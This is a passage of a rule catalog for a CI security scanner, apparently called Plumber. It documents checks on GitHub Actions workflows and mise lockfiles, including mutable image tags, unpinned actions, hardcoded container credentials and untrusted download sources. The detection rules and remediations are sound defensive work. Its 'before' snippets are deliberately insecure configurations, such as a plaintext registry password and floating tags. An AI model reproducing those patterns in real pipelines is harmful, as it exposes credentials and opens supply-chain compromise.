# GitHub Actions rule catalog

Reference for every rule Plumber runs against GitHub Actions
workflows. Each entry gives the trigger, the risk, and a compilable
**before / after** remediation so you can drop the fix in without
reading the upstream docs.

## Table of contents

### Supply chain — `1xx`

| Code | Name | Severity |
| :--- | :--- | :--- |
| [ISSUE-102](#issue-102--image-mutable-tag) | `image-mutable-tag` | high |
| [ISSUE-103](#issue-103--image-not-pinned-by-digest) | `image-not-pinned-by-digest` | high |
| [ISSUE-701](#issue-701--action-unpinned) | `action-unpinned` | high |
| [ISSUE-713](#issue-713--action-authorized-sources) | `action-authorized-sources` | high |
| [ISSUE-704](#issue-704--container-hardcoded-credentials) | `container-hardcoded-credentials` | **critical** |
| [ISSUE-705](#issue-705--cache-poisoning) | `cache-poisoning` | high |
| [ISSUE-706](#issue-706--dockerfile-unpinned-base) | `dockerfile-unpinned-base` | medium |
| [ISSUE-702](#issue-702--action-archived-repo) | `action-archived-repo` | high _(API)_ |
| [ISSUE-707](#issue-707--impostor-commit) | `impostor-commit` | **critical** _(API)_ |
| [ISSUE-708](#issue-708--ref-version-mismatch) | `ref-version-mismatch` | medium _(API)_ |
| [ISSUE-709](#issue-709--stale-action-ref) | `stale-action-ref` | low _(API)_ |
| [ISSUE-712](#issue-712--release-workflow-unsigned) | `release-workflow-unsigned` | medium |
| [ISSUE-402](#issue-402--ref-confusion) | `ref-confusion` | medium _(API)_ |
| [ISSUE-703](#issue-703--known-vulnerable-action) | `known-vulnerable-action` | **critical** _(API)_ |
| [ISSUE-711](#issue-711--superfluous-action) | `superfluous-action` | low |
| [ISSUE-715](#issue-715--action-obfuscated-remote-exec) | `action-obfuscated-remote-exec` | **critical** _(API)_ |
| [ISSUE-714](#issue-714--action-mutable-remote-exec) | `action-mutable-remote-exec` | high _(API)_ |
| [ISSUE-716](#issue-716--action-source-unverifiable) | `action-source-unverifiable` | low _(API)_ |
| [ISSUE-718](#issue-718--workflow-lockfile-missing-reference) | `workflow-lockfile-missing-reference` | medium |

### Expressions & injections — `2xx`

| Code | Name | Severity |
| :--- | :--- | :--- |
| [ISSUE-207](#issue-207--template-injection) | `template-injection` | **critical** |
| [ISSUE-208](#issue-208--insecure-commands) | `insecure-commands` | high |
| [ISSUE-209](#issue-209--github-env-injection) | `github-env-injection` | **high** |
| [ISSUE-210](#issue-210--bot-conditions) | `bot-conditions` | high |
| [ISSUE-211](#issue-211--unsound-condition) | `unsound-condition` | medium |
| [ISSUE-212](#issue-212--unsound-contains) | `unsound-contains` | medium |
| [ISSUE-213](#issue-213--unsafe-github-context-dump) | `unsafe-github-context-dump` | high |
| [ISSUE-214](#issue-214--unpinned-package-install) | `unpinned-package-install` | medium |
| [ISSUE-215](#issue-215--template-injection-vars) | `template-injection-vars` | low |

### Secrets, credentials & permissions — `3xx`

| Code | Name | Severity |
| :--- | :--- | :--- |
| [ISSUE-301](#issue-301--retired) | _retired (gitleaks removal, #310 — slot must not be reused)_ | — |
| [ISSUE-302](#issue-302--secrets-inherit) | `secrets-inherit` | high |
| [ISSUE-303](#issue-303--unredacted-secrets) | `unredacted-secrets` | high |
| [ISSUE-801](#issue-801--undocumented-permissions) | `undocumented-permissions` | medium |
| [ISSUE-305](#issue-305--secrets-outside-env) | `secrets-outside-env` | medium |
| [ISSUE-306](#issue-306--github-app-skip-revoke) | `github-app-skip-revoke` | high |
| [ISSUE-307](#issue-307--artipacked) | `artipacked` | low |
| [ISSUE-310](#issue-310--artipacked-exfiltrated) | `artipacked-exfiltrated` | high |
| [ISSUE-308](#issue-308--secrets-dynamic-index) | `secrets-dynamic-index` | low |
| [ISSUE-309](#issue-309--overprovisioned-secrets) | `overprovisioned-secrets` | **critical** |

### Triggers & composition — `4xx`

| Code | Name | Severity |
| :--- | :--- | :--- |
| [ISSUE-411](#issue-411--unverified-scripts) | `unverified-scripts` | high |
| [ISSUE-802](#issue-802--dangerous-triggers) | `dangerous-triggers` | **critical** |
| [ISSUE-804](#issue-804--pull-request-target-with-head-checkout) | `pull-request-target-with-head-checkout` | **critical** |

### Access & authorisation — `5xx`

| Code | Name | Severity |
| :--- | :--- | :--- |
| [ISSUE-803](#issue-803--excessive-permissions) | `excessive-permissions` | high |
| [ISSUE-510](#issue-510--tag-unprotected) | `tag-unprotected` | **critical** _(API)_ |
| [ISSUE-511](#issue-511-issue-512--runner-unauthorized-runner-unknowable) | `runner-unauthorized` | high |
| [ISSUE-512](#issue-511-issue-512--runner-unauthorized-runner-unknowable) | `runner-unknowable` | high |

### Workflow hygiene — `6xx`

| Code | Name | Severity |
| :--- | :--- | :--- |
| [ISSUE-422](#issue-422--anonymous-definition) | `anonymous-definition` | low |
| [ISSUE-423](#issue-423-invalid-workflow) | `invalid-workflow` | low |
| [ISSUE-418](#issue-418--missing-concurrency) | `missing-concurrency` | medium |
| [ISSUE-419](#issue-419--workflow-misfeature) | `workflow-misfeature` | medium |
| [ISSUE-420](#issue-420--workflow-obfuscation) | `workflow-obfuscation` | high |
| [ISSUE-421](#issue-421--use-trusted-publishing) | `use-trusted-publishing` | high |
| [ISSUE-901](#issue-901--dependabot-insecure-exec) | `dependabot-insecure-exec` | **critical** |
| [ISSUE-902](#issue-902--dependabot-missing-cooldown) | `dependabot-missing-cooldown` | low |
| [ISSUE-903](#issue-903--dependency-update-tool-missing) | `dependency-update-tool-missing` | medium |
| [ISSUE-904](#issue-904--sast-workflow-missing) | `sast-workflow-missing` | low |
| [ISSUE-905](#issue-905--security-policy-missing) | `security-policy-missing` | low |

### Package managers and lockfiles — `10xx` (mise)

| Code | Name | Severity |
| :--- | :--- | :--- |
| [ISSUE-1001](#issue-10xx--mise-en-place) | `mise-lockfile-missing` | high |
| [ISSUE-1002](#issue-10xx--mise-en-place) | `mise-lockfile-disabled` | high |
| [ISSUE-1003](#issue-10xx--mise-en-place) | `mise-tool-not-locked` | high |
| [ISSUE-1004](#issue-10xx--mise-en-place) | `mise-checksum-missing` | high |
| [ISSUE-1005](#issue-10xx--mise-en-place) | `mise-provenance-untrusted` | medium |
| [ISSUE-1006](#issue-10xx--mise-en-place) | `mise-provenance-missing` | medium |
| [ISSUE-1007](#issue-10xx--mise-en-place) | `mise-platform-not-locked` | low |
| [ISSUE-1008](#issue-10xx--mise-en-place) | `mise-lockfile-outdated-format` | low |
| [ISSUE-1009](#issue-10xx--mise-en-place) | `mise-tool-versions-unlocked` | medium |
| [ISSUE-1010](#issue-10xx--mise-en-place) | `mise-missing` | medium |
| [ISSUE-1011](#issue-1011-and-issue-1012--mise-versions) | `mise-version-forbidden` | high |
| [ISSUE-1012](#issue-1011-and-issue-1012--mise-versions) | `mise-version-unreadable` | high |
| [ISSUE-1013](#issue-1013-to-issue-1016--mise-sources) | `mise-tool-untrusted` | high |
| [ISSUE-1014](#issue-1013-to-issue-1016--mise-sources) | `mise-registry-untrusted` | high |
| [ISSUE-1015](#issue-1013-to-issue-1016--mise-sources) | `mise-replacement-untrusted` | high |
| [ISSUE-1016](#issue-1013-to-issue-1016--mise-sources) | `mise-option-untrusted` | medium |
| [ISSUE-1018](#issue-10xx--mise-en-place) | `mise-download-not-locked` | high |
| [ISSUE-1019](#issue-10xx--mise-en-place) | `mise-local-config-committed` | high |
| [ISSUE-1017](#issue-1017--mise-tasks-missing) | `mise-tasks-missing` | medium |

### Run / output conventions

- Every finding prints a clickable `↳ at <file>:<line>` — `Ctrl+click`
  in a VS Code terminal opens the exact job.
- Severity counts drive the **Plumber score** (A–E). Rules tagged
  _(API)_ call the GitHub REST API in process via `go-gh` (never the
  `gh` binary). A GitHub analyze needs a token; with
  `PLUMBER_DISABLE_GITHUB_API=1` it runs without the API, and these rules
  stay silent.
- To turn a rule off, either disable its `ControlName` in
  `.plumber.yaml` or pass `--skip-controls <control-name>`. The
  mapping lives in [`control/codes.go`](../control/codes.go).

---

## ISSUE-10xx — `mise-en-place`

**Control:** `mise-en-place`, configured by the top-level `mise` block

Many teams use [mise](https://mise.jdx.dev) to pin the tools their CI
runs (terraform, linters, scanners, runtimes). The workflow then shrinks to
`mise install`, and what CI installs is decided by `mise.toml` and
`mise.lock`. This check reads both files from the local checkout, or,
without one (a remote `--project` run), from the repository at the analyzed
commit through the GitHub or GitLab API. It never runs mise.

Every committed mise config is checked, in any directory. The walk skips
`.git`, `node_modules`, `vendor`, hidden directories other than `.config`
and `.mise`. A mise local config (`*.local.toml`) that git tracks is
ISSUE-1019; this check does not judge it as a config, but the versions
and sources checks do, since mise loads it. An untracked one, a
developer's own, is not read at all. Each config pairs with the
lockfile next to it (`mise.toml` and `mise.lock`, `mise.<env>.toml` and
`mise.<env>.lock`, a `conf.d/` fragment and the `mise.lock` of the
directory holding `conf.d/`). When the root config sets
`[monorepo] lockfile = true`, subproject configs pair with the root
lockfiles.

Codes are numbered in sequence across the control. Each one has a
`subject` in the catalog, so the codes of one check can be filtered
together.

| Code | Subject | Finding | Severity |
| :--- | :--- | :--- | :--- |
| ISSUE-1001 | lockfile | A config declares `[tools]` but its lockfile is not committed | high |
| ISSUE-1002 | lockfile | A config sets `[settings] lockfile = false` | high |
| ISSUE-1003 | lockfile | A tool request has no lock entry whose `specifiers` contain it | high |
| ISSUE-1004 | lockfile | A locked download has a `url` but no `checksum` (`requireChecksums`) | high |
| ISSUE-1005 | lockfile | A locked download records a `provenance` kind outside `trustedProvenance` | medium |
| ISSUE-1006 | lockfile | A locked download of a backend in `requireProvenance` has no `provenance` | medium |
| ISSUE-1007 | lockfile | A tool that locks downloads misses a platform in `requiredPlatforms` | low |
| ISSUE-1008 | lockfile | `lockfile_version` is below `minimumLockfileVersion` | low |
| ISSUE-1009 | lockfile | A tool is declared in asdf's `.tool-versions` and in no mise config of the same directory | medium |
| ISSUE-1010 | presence | `required: true` and the repository has no mise config | medium |
| ISSUE-1018 | lockfile | A tool is locked with no download data (`requireChecksums`): a binary backend (aqua, github, gitlab, ubi, http) with no platform table, or a platform with neither `url` nor `checksum` | high |
| ISSUE-1019 | lockfile | A mise local config (`mise.local.toml`, `mise.<env>.local.toml`, `config.local.toml`, `conf.d/*.local.toml`) is committed; [mise says it must not be](https://mise.jdx.dev/glossary.html#mise-local-toml) | high |

ISSUE-1003 fails closed. A request Plumber cannot read statically (a
`{{ ... }}` template), an unquoted version (`node = 24`, which mise
itself rejects) and a format 0 lockfile (it records no `specifiers`)
are reported as not locked, never passed.

A mise file that cannot be read stops the run with an error and no
report: a config or lockfile that is not valid TOML, a file over 2 MiB,
or a symlink that points outside the repository, at a device, or
nowhere. Plumber reads every mise file first, then lists every file that
failed in one error. A symlink that resolves to a file inside the
repository is followed, as mise follows it. Files under `exemptPaths` do
not stop the run, unless a checked config pairs with that lockfile.

`.tool-versions` is read for ISSUE-1009 only, so only when the lockfile
check runs. An asdf plugin name that mise reads as one of its tools
(`nodejs` for `node`, `golang` for `go`) counts as that tool.
Idiomatic version files (`.nvmrc`, `.node-version`, `.python-version`
and the like), which mise reads only for the tools listed in its
`idiomatic_version_file_enable_tools` setting, are not read.

`[settings] lockfile = false` applies to every config below it that
does not set `lockfile` itself, as mise applies it. ISSUE-1002 is raised
on the config that sets it. A subproject that inherits it is only
reported itself when that config is under `exemptPaths`. ISSUE-1010 needs `required: true`; a `.tool-versions` file
alone does not count as a mise config.
List the tool in `exemptPackages`, or the path in `exemptPaths` (for
example `examples/**` for fixtures), when the exception is intentional.

```toml
# ❌ before: mise.toml with no mise.lock committed (ISSUE-1001)
[tools]
terraform = "1.9.8"
```

**Fix.** Set `[settings] lockfile = true`, run `mise lock`, commit
`mise.lock`, and install with `mise install --locked` in CI.

**Remote runs.** Plumber lists the repository tree once (GitHub: one
`git/trees?recursive=1` request; GitLab: the recursive tree, 100 entries a
page), then reads the mise files in batched GraphQL queries of 50 files
(GitLab asks the sizes first, so a file over 2 MiB is never downloaded).
A file only a task include or a symlink reaches is read in a later batch,
up to 4 more. Two cases fall back to one request per file: a GitHub file
whose GraphQL text is truncated or not byte-exact (read over the contents
API), and a GitLab instance that does not answer the `blobs` query (older
than 13.11). An empty repository has no mise file.

**Not evaluated** when the mise files were not read for the run: a
repository too large to read remotely (a tree GitHub cannot list in full,
over 100,000 entries or 7 MB, or more than 5,000 files to fetch) leaves
the control not evaluated and the run degraded, and a checkout reads it
in full; in platform mode, a policy that turns mise on over a run that did
not read them. The control never passes on data it did not read. An enabled `mise` block with no check block and no
`required: true` reports the control as needing configuration.

**Config.** `mise` is a top-level key of `.plumber.yaml`, next to `gitlab`
and `github`, because it does not depend on the provider. When the block
is missing or sets `enabled: false`, Plumber reads no mise file and
reports nothing. `requireChecksums` is on unless set to `false`.
`trustedProvenance` defaults to every kind mise records (`slsa`,
`github-attestations`, `cosign`, `minisign`).

```yaml
version: "2.0"
gitlab:
  controls: ...
github:
  controls: ...
mise:
  enabled: true
  required: false     # true: a repository with no mise config is ISSUE-1010
  lockfile:
    enabled: true
    requireChecksums: true
    # requireProvenance: ["aqua:*"]
    # trustedProvenance: [slsa, github-attestations, cosign, minisign]
    # requiredPlatforms: [linux-x64, linux-arm64]
    # minimumLockfileVersion: 1
  exemptPackages: []
  exemptPaths: []     # globs: `*` within a directory, `**` across
```

---

## ISSUE-1011 and ISSUE-1012 — `mise-versions`

**Severity:** `high` • **Control:** `mise-en-place`, configured by the top-level `mise.versions` block

A tool request in a mise config matches a pattern of `forbiddenVersions`
(globs). The check reads the request as written in the config, where
people review it. With `latest`, the lockfile still pins a version, but
the next `mise lock --bump`, `mise upgrade` or regenerated lockfile moves
it with no change in `mise.toml`, so nobody reviews the new version.

| Code | Finding | Severity |
| :--- | :--- | :--- |
| ISSUE-1011 | A tool request matches a pattern of `forbiddenVersions` | high |
| ISSUE-1012 | A tool request cannot be read statically: a `{{ ... }}` template, an empty or unquoted version | high |

The check covers the same configs as the lockfile check, with or without
a lockfile. It fails closed: a request Plumber cannot read statically
can't be checked against `forbiddenVersions`, so it is ISSUE-1012, never
passed. A mise
config that cannot be parsed stops the run, as for the lockfile check. The
versions check alone reads no lockfile and no `.tool-versions`, so an
unreadable one does not stop it.
`exemptPackages` and `exemptPaths` apply as for the lockfile check.

```toml
# ❌ before: mise.toml
[tools]
terraform = "latest"
node = "lts"

# ✅ after
[tools]
terraform = "1.9.8"
node = "24.11.1"
```

**Fix.** Write an exact version, run `mise lock`, and commit both files.

**Config.** The list below is the `plumber:default` one. It does not catch
a bare major such as `node = "24"`, which mise resolves to the newest
`24.x` when it locks. It leaves out `ref:*` on purpose: a ref pinned to a
commit SHA cannot move. Add `"ref:*"` to forbid every git ref, branches
and tags included.

```yaml
mise:
  versions:
    enabled: true
    forbiddenVersions: [latest, lts, "lts/*", "lts-*", stable, nightly, beta, "branch:*", "path:*", system, "sub-*", "prefix:*"]
```

---

## ISSUE-1013 to ISSUE-1016 — `mise-sources`

**Control:** `mise-en-place`, configured by the top-level `mise.sources` block (off unless written)

Where mise fetches a tool from depends on the tool, the URL its lockfile
records, and any redirect the config sets. This check holds each of them
to a list kept outside the repository.

| Code | Finding | Severity |
| :--- | :--- | :--- |
| ISSUE-1013 | A tool matches no `trustedTools` pattern | high |
| ISSUE-1014 | A download URL locked in `mise.lock` matches no `trustedRegistries` pattern | high |
| ISSUE-1015 | A `[settings] url_replacements` target matches no `trustedReplacement` pattern | high |
| ISSUE-1016 | A trusted tool sets a URL option that matches no `trustedOptions` pattern | medium |

**ISSUE-1013.** `trustedTools` is matched against the tool's full mise
name. A tool key with a backend (`aqua:jqlang/jq`, `github:org/repo`) is
its own name. A shorthand (`terraform = "1.9.8"`) is resolved by mise's
registry, so Plumber takes the `backend` its `mise.lock` entry records.
A shorthand with no matching lock entry can't be traced to a backend, and
is never passed. When the lockfile check runs, it reports the missing
entry (ISSUE-1001 or ISSUE-1003), so ISSUE-1013 stays quiet and the gap
is reported once. With the lockfile check off, for a config that sets
`lockfile = false`, or for one whose lockfile is unknown (its root
config is exempt and unreadable), the tool is ISSUE-1013. A committed
`*.local.toml` is judged like any other config. `.tool-versions` is not
judged here: ISSUE-1009 covers it.

**ISSUE-1014.** Each platform entry of `mise.lock` records the `url`
`mise install --locked` downloads, so a change to `mise.lock` alone can
point a trusted tool at any host. Every recorded URL of a trusted tool
must match `trustedRegistries`. Leave the key out and the URLs are not
checked; `[]` trusts none.

**ISSUE-1015.** mise sends a download to its `url_replacements` target
first, while `mise.lock` keeps the original URL, so the lockfile alone
does not show it. A replacement set from the pipeline
(`MISE_URL_REPLACEMENTS`) is not read yet.

**ISSUE-1016** covers `api_url`, which points the github backend at
another host and turns off its attestation checks, `url` and
`platforms.<os-arch>.url`, which download that address instead of a
release asset, and the pypi/pipx options `registry_url`, `indexes`,
`pipx_args`, `uvx_args` and the index variables of `install_env`.
For `pipx_args` and `uvx_args`, every URL in the arguments is judged on
its own, whatever flag carries it (`--index-url`, `-i`, `--pip-args`,
...): an argument with no URL, such as `--include-deps`, is not
reported. The `install_env`
variables are pip's, uv's (`UV_INDEX`, `UV_DEFAULT_INDEX`,
`UV_EXTRA_INDEX_URL`, `UV_INDEX_URL`), Go's proxy and checksum database
ones, and npm's registry, scoped ones included.
`asset_pattern` is not reported: it picks an asset of the same release.
Mirror settings such as `go.download_mirror` or `node.mirror_url` are not
read. The locked URL (ISSUE-1014) covers binary backends only: a go,
npm, cargo or pip tool locks no URL.

A tool that is not trusted gets ISSUE-1013 alone: its URLs and options
are not judged.

```toml
# ❌ before: mise.toml
[settings.url_replacements]
"https://releases.hashicorp.com/" = "https://mirror.example.com/"   # ISSUE-1015

[tools]
"github:someone/tool" = "1.2.3"                                     # ISSUE-1013
"github:my-org/cli" = { version = "2.0.0", api_url = "https://ghe.example.com/api/v3" }  # ISSUE-1016
```

**Fix.** Install a trusted tool, drop the replacement or the option, or
add it to the matching list once you have reviewed it. `exemptPackages`
and `exemptPaths` apply as for the other mise checks. A mise file that
cannot be read stops the run.

**Config.** Off in `plumber:default`: write the block to turn it on.
Patterns are globs, matched case-insensitively.

```yaml
mise:
  sources:
    enabled: true
    trustedTools: ["core:*", "aqua:*", "github:my-org/*"]
    trustedRegistries: ["https://github.com/*", "https://nodejs.org/*"]
    trustedReplacement: []
    trustedOptions: ["https://ghe.example.com/*"]
```

---

## ISSUE-1017 — `mise-tasks-missing`

**Severity:** `medium` • **Control:** `mise-en-place`, configured by the top-level `mise.tasks` block (off unless written)

When CI runs `mise run <task>`, the tasks a project declares are the steps
that actually run. This check makes every mise project declare the tasks
the organization expects.

A mise project is a directory holding a mise config. Its tasks are the
ones `mise run` sees there:
- `[tasks.<name>]` tables of its configs
- TOML task files and executable files of its task directories
  (`mise-tasks/`, `.mise-tasks/`, `.mise/tasks/`, `.config/mise/tasks/`,
  `mise/tasks/`, or the paths in `task_config.includes`)
- the tasks of every parent directory's configs, which mise makes
  available in subdirectories

A file in a task directory counts only when it is executable, since mise
loads nothing else. File task names follow mise: `mise-tasks/db/migrate.sh`
is `db:migrate`, `mise-tasks/test/_default` is `test`. Include paths can use
`{{ config_root }}` and globs (`*` within a directory, `**` across).
Symlinks are followed only when they resolve inside the repository.

What `mise run` sees without `MISE_ENV` is what counts: the tasks and
includes of a `mise.<env>.toml` are left out, and `[settings]`
`task.disable_paths` and `task.skip` drop the tasks they name. Task files
are only read when this check is on; a TOML task file that cannot be
parsed then stops the run, like any other mise file.

`required` is a list of tasks. Each entry matches a task name or alias,
globs allowed (`lint:*`). One finding per project that misses any of
them, listing what it misses.

It fails closed: tasks from a remote include (`git::`, `oci::`, `zip::`), a
templated include, a path outside the repository, or an include too large
to read (over 20,000 files) never satisfy the requirement, and the finding
names those includes.

```text
 MED   ISSUE-1017  `svc/api/mise.toml` does not declare the required tasks: missing `test` and `scan`
```

**Fix.** Declare the missing tasks (`[tasks.test]` in `mise.toml`, or an
executable `mise-tasks/test`), or list the project's path in
`exemptPaths`.

**Config.** Off in `plumber:default`: write the block to turn it on.

```yaml
mise:
  tasks:
    required: [lint, test, scan]
```

---

## ISSUE-102 — `image-mutable-tag`

**Severity:** `high` • **Control:** `containerImageMustNotUseForbiddenTags`

A job's `container.image`, or the image of one of its `uses: docker://…`
steps, uses a tag that appears in the configured forbidden list
(`latest`, `dev`, `main`, glob patterns). An image written without a tag
(`container: node`, `uses: docker://alpine`) is the `latest` Docker
pulls, and is judged as such. Mutable tags
let the registry maintainer — or an attacker who compromises the
registry — swap the image under the job's feet.

```yaml
# ❌ before
jobs:
  build:
    container: node:latest
    runs-on: ubuntu-latest
```

```yaml
# ✅ after — immutable tag
jobs:
  build:
    container: node:20.11.0
    runs-on: ubuntu-latest
```

**Config.** `containerImageMustNotUseForbiddenTags.tags` — list of tags
to forbid. `exemptImages` lists images this rule and ISSUE-103 skip
while they use one of those tags, matched on the reference without tag
or digest, with the glob syntax of `trustedUrls`. On any other tag the
image is checked as usual. Docker Hub spellings are equivalent: `debian`
also matches `docker.io/library/debian`. Exempted images are named
under "Exempted by configuration" in the report, so the exemption stays
visible in review.

```yaml
containerImageMustNotUseForbiddenTags:
  tags: [latest, dev]
  containerImagesMustBePinnedByDigest: true
  exemptImages:
    - ghcr.io/my-org/report-tool
```

With this configuration `ghcr.io/my-org/report-tool:latest` (with or
without a digest) raises nothing, while `ghcr.io/my-org/report-tool:v1.0.2`
still raises ISSUE-103.

---

## ISSUE-103 — `image-not-pinned-by-digest`

**Severity:** `high` • **Control:** `containerImageMustNotUseForbiddenTags`

When `containerImagesMustBePinnedByDigest: true`, every `container:`
image and every `uses: docker://…` step image must carry a `@sha256:…`
digest. Even a version tag like `20.11.0` can be re-pushed by the
registry owner; only the digest is cryptographically stable. A workflow
lockfile (`.github/workflows/actions.lock`) pins action commits, not
images, so it changes nothing here.

```yaml
# ❌ before
jobs:
  build:
    container: node:20.11.0
    steps:
      - uses: docker://alpine:3.20
```

```yaml
# ✅ after — digest pin
jobs:
  build:
    container: node:20.11.0@sha256:8b9bc5f36ba5c7c4b3f1e6d0c7a2e9f8b3d1c0a9b2e3c4d5f6a7b8c9d0e1f2a3
    steps:
      - uses: docker://alpine:3.20@sha256:d9e853e87e55526f6b2917df91a2115c36dd7c696a35be12163d44e6e2a4b6bc
```

Tip: `docker inspect --format='{{index .RepoDigests 0}}' node:20.11.0`
prints the digest for the tag you just pulled.

**Config.** Images on `exemptImages` are not checked while they use a
forbidden tag (see ISSUE-102).

---

## ISSUE-701 — `action-unpinned`

**Severity:** `high` • **Control:** `actionsMustBePinnedByCommitSha`

A workflow step references a third-party action with a mutable ref —
a tag (`@v4`) or a branch (`@main`). Tags and branches are mutable: the
maintainer can retag them, and anyone who compromises the maintainer
account can too. The **tj-actions/changed-files** compromise of March
2025 (CVE-2025-30066) propagated exactly this way across hundreds of
repos.

```yaml
# ❌ before
- uses: peaceiris/actions-gh-pages@v3
```

```yaml
# ✅ after — 40-char commit SHA + documenting comment
- uses: peaceiris/actions-gh-pages@4f9cc6602b3c52e6dd3ff78e1a74bbf0d0a45c9a # v3.9.3
```

**Immutable releases.** When the action's maintainer publishes
[immutable releases](https://docs.github.com/en/code-security/supply-chain-security/understanding-your-software-supply-chain/immutable-releases),
the tag of such a release can never be moved or deleted, so it carries
the same guarantee as a commit SHA. Plumber reads the release of the
exact tag (`GET /repos/{owner}/{repo}/releases/tags/{tag}`, once per
`owner/repo@tag` per run) and accepts the reference when it reports
`immutable: true`. This applies to step `uses:` and to job-level
reusable-workflow calls.

```yaml
# ✅ accepted — v7.4.0 is an immutable release
- uses: docker/build-push-action@v7.4.0
# ❌ still reported — the floating major has no release behind it
- uses: docker/build-push-action@v7
```

Everything else is still reported: a mutable release, a tag without a
release, a branch, and a tag that a same-named branch shadows. The
check fails closed: without a GitHub token, or when the release cannot
be read (the run lists it as a check that could not be completed), the
reference is reported. Accepted references show in the terminal under
"Pinned By Immutable Release" and in the JSON report under
`actionPinningResult.immutableReleaseRefs`, each with
`"pinnedVia": "immutable_release"`, and are counted in
`metrics.actionRefsImmutableRelease`.

**Workflow lockfiles.** GitHub's
[workflow dependency lockfiles](https://docs.github.com/en/actions/concepts/security/workflow-dependency-lockfiles)
(public preview) let a repository commit
`.github/workflows/actions.lock`, generated by
`gh extension install github/gh-actions-lock && gh actions-lock`. The
runner then executes the commit the lockfile records for each
dependency, even when the workflow keeps a readable tag. When the
analyzed branch holds that file (a regular file; a directory or a
symlink of that name does not count), the control still runs, with this
split:

| Reference | Accepted with a lockfile? |
|---|---|
| Step `uses:` in a workflow the lockfile lists under `workflows:`, with that reference listed and a `dependencies:` entry (a same-repo reusable workflow counts by its own file) | yes, the runner executes the locked commit |
| Step `uses:` in a workflow the lockfile does not list, or whose entry does not list the reference | no, the runner resolves the ref live |
| Step inside a `./` or `$/` composite of the repository, with the reference listed in the workflow's entry and a `dependencies:` entry | yes, the runner executes the locked commit |
| Step inside a `./` or `$/` composite of the repository whose reference the workflow's entry does not list | no, the step fails in a listed workflow (ISSUE-718) |
| Job-level reusable-workflow call (`jobs.<id>.uses: owner/repo/.github/workflows/x.yml@v1`) | no, it still needs a commit SHA |
| Step `uses:` inside a reusable workflow of another repository | no, it is checked as without a lockfile |

Accepted step references show in the terminal under "Pinned By
Workflow Lockfile", with a note naming the lockfile and the reusable
workflow gap, and in the JSON report under
`actionPinningResult.workflowLockfileRefs`, each with
`"pinnedVia": "workflow_lockfile"`, next to
`actionPinningResult.workflowLockfile` and
`metrics.actionRefsWorkflowLockfile`. A reusable-workflow call reported
on such a branch says `which workflow lockfiles do not cover`, and a
step of a workflow the lockfile does not list says `which the workflow
lockfile does not list`: run `gh actions-lock <workflow-path>` to
onboard it.

GitHub applies the lockfile per workflow file. A workflow the lockfile
does not list runs as if there were no lockfile, even for an action
that has a `dependencies:` entry, and a job of a same-repo reusable
workflow follows the listing of the called file, not its caller's
([test/2026-12-18-lockfile-partial-onboarding](https://github.com/getplumber-examples/github-actions-miscellaneous-knowledge/tree/test/2026-12-18-lockfile-partial-onboarding)).
Plumber reads the `workflows:` and `dependencies:` sections the same
way: owner and repository compare case-insensitively (`gh actions-lock`
writes them lowercased), the ref exactly. A lockfile Plumber cannot
read (not YAML, an unknown `version`) locks no step and prints a
warning. What GitHub does not check, such as an exact tag
locked to an older commit of its history (labs 10, 11 and 20 of the
[lockfile test bed](https://github.com/Exypte/lock-file-consumer)), is about
the lockfile's own content and belongs to the consistency control
planned in #542. Lockfiles are not
available on GitHub Enterprise Server, so SHA pinning stays the first
remediation.

**Same-repository actions.** A `uses: $/path` step (the
[self-repository syntax](https://github.blog/changelog/2026-07-30-reference-same-repository-actions-with-self-repository-syntax/))
runs the action of the repository that writes it, at the running
commit: Plumber reads it from the scanned tree like a `./` action, and
a `$/` written in another repository's composite or reusable workflow
from that repository at its ref. The remote actions a `$/` composite
uses run at the commits the calling workflow's entry locks, and so do
those of a `./` composite. `gh actions-lock` cannot list what a `./`
composite uses, though, so its entry names them only when the workflow
uses the same reference itself: `gh actions-lock --migrate-local-actions`
rewrites the composite to `$/`. The runner refuses an onboarded workflow that uses
a reference its entry does not list; ISSUE-718 reports it
([test/2026-12-18-lockfile-local-actions](https://github.com/getplumber-examples/github-actions-miscellaneous-knowledge/tree/test/2026-12-18-lockfile-local-actions)).

**Reusable workflows and lockfiles.** Reusable workflows are not part
of the lockfile schema
([deferred by the gh-actions-lock maintainers](https://github.com/github/gh-actions-lock/issues/194#issuecomment-6293973418)),
so the ref of a reusable-workflow call is never locked: it runs at
whatever its tag or branch points to. A workflow that calls a reusable
workflow also fails to start when the called tag ships no lockfile of
its own (`startup_failure` "missing a lockfile: …hello.yml@v3.0.0",
[lab 28](https://github.com/Exypte/lock-file-consumer/pull/31)). That makes the callee's lockfile a run-time requirement, not
a pin of the call, so every reusable-workflow reference is still checked
on its own. The steps of a reusable workflow from another repository
fall under that repository's lockfile, which Plumber does not read yet,
so they are reported as they would be without any lockfile.

**Config.** Enabled by default in the generated `.plumber.yaml`.
`trustedOwners: [actions, github]` exempts first-party GitHub-owned
actions so the initial signal stays focused on the third-party
surface. Owner and repository match without regard to case, as GitHub
resolves them: `actions` covers `Actions/checkout`. An entry with a
path below the repository matches that path exactly. Pair with Dependabot
(`version-update-strategy: sha-and-version`) to keep pins fresh, or
set `enabled: false` on projects that are not yet ready to migrate.

**Nested references.** A reference pulled in by a composite action or
by a workflow called in another repository is judged like a direct one,
at the same severity. Its message ends its finding part with
`pulled in via <outer> > ...` (the chain, outermost first), and its
link points at the line of the container that declares it, while the
finding's location stays the workflow step that pulls the chain in.
The trusted-owner exemption applies to the reference itself: a
composite of `actions/*` or `github/*` is exempt, a third-party action
it pulls in is judged. The fix is on the outermost action: pin it to a
commit whose chain pins, vendor the chain into `./.github/actions/`
and pin it there, or ask the container's maintainer to pin it.
The message closes on this fix in place of the direct one, the GitLab
SAST solution gives it in full, and the SARIF result names the
container line at the end of its message, linked to the file on GitHub
(its one location stays the workflow step: Code Scanning rejects an
upload that points outside the repository).

---

## ISSUE-704 — `container-hardcoded-credentials`

**Severity:** `critical` • **Control:** `containerCredentialsMustComeFromSecrets`

`container.credentials.password` is a plain string committed to git
history. Anyone with clone access — including the entire public on a
public repo — can retrieve it; rotation means rewriting history.

```yaml
# ❌ before
jobs:
  build:
    container:
      image: ghcr.io/org/private:latest
      credentials:
        username: myuser
        password: hunter2
```

```yaml
# ✅ after — secret reference
jobs:
  build:
    container:
      image: ghcr.io/org/private:latest
      credentials:
        username: ${{ secrets.DOCKER_USERNAME }}
        password: ${{ secrets.DOCKER_PASSWORD }}
```

---

## ISSUE-705 — `cache-poisoning`

**Severity:** `high` • **Control:** `untrustedTriggersMustNotWriteCache`

A job runs on an event GitHub restricts to read-only cache access, and its
`cache-mode` grants write. GitHub isolates caches by ref: a run restores
caches saved for its own ref and for the default branch. Only `push`,
